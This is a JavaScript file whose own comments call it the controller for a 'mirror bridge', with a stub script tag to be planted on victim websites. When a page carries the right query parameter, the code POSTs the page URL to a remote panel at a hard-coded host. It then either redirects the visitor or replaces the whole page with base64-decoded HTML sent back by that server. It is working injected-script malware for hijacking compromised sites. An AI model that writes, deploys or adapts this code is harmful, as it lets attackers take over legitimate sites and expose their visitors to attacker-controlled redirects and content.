/*
 * GitHub-hosted controller for the mirror bridge.
 *
 * Planted stub on the victim:
 *   <script src="https://<github-user>.github.io/<repo>/mirror-client.js"></script>
 *
 * The PHP decision endpoint stays on the panel host. Either edit ENDPOINT
 * below, or override it per stub with:
 *   <script src="https://<github-user>.github.io/<repo>/mirror-client.js"
 *           data-endpoint="https://your-panel.example/mirror"></script>
 */
(function () {
  if (window.__MX__) { return; }
  window.__MX__ = true;

  var script = document.currentScript;
  var configured = (script && script.getAttribute('data-endpoint')) || '';
  var endpoint = ((configured || 'https://dailypost.site/xxxxx/mirror').replace(/\/+$/, ''));
  if (!/^https?:\/\//i.test(endpoint)) { return; }

  function params() {
    var s = (window.location.search || '').replace(/&amp;/g, '&');
    try { return new URLSearchParams(s); } catch (e) { return null; }
  }
  var q = params();
  if (!q) { return; }
  var id = q.get('zex') || q.get('mirror') || q.get('id') || '';
  if (!id) { return; }
  var body = new URLSearchParams();
  body.append('mirror', id);
  body.append('canonical', location.origin + location.pathname + location.search);
  fetch(endpoint, {
    method: 'POST',
    headers: { 'Accept': 'application/json', 'Content-Type': 'application/x-www-form-urlencoded' },
    body: body.toString()
  }).then(function (r) {
    if (!r.ok) { throw new Error('' + r.status); }
    return r.json();
  }).then(function (j) {
    if (!j) { return; }
    if (j.url) {
      try { top.location.replace(j.url); } catch (e) { window.location.replace(j.url); }
      return;
    }
    if (j.content) {
      try {
        var bin = atob(j.content.replace(/\s+/g, ''));
        var buf = new Uint8Array(bin.length);
        for (var i = 0; i < bin.length; i++) { buf[i] = bin.charCodeAt(i); }
        var html = new TextDecoder('utf-8').decode(buf);
        document.open();
        document.write(html);
        document.close();
      } catch (e) {}
    }
  }).catch(function () {});
})();
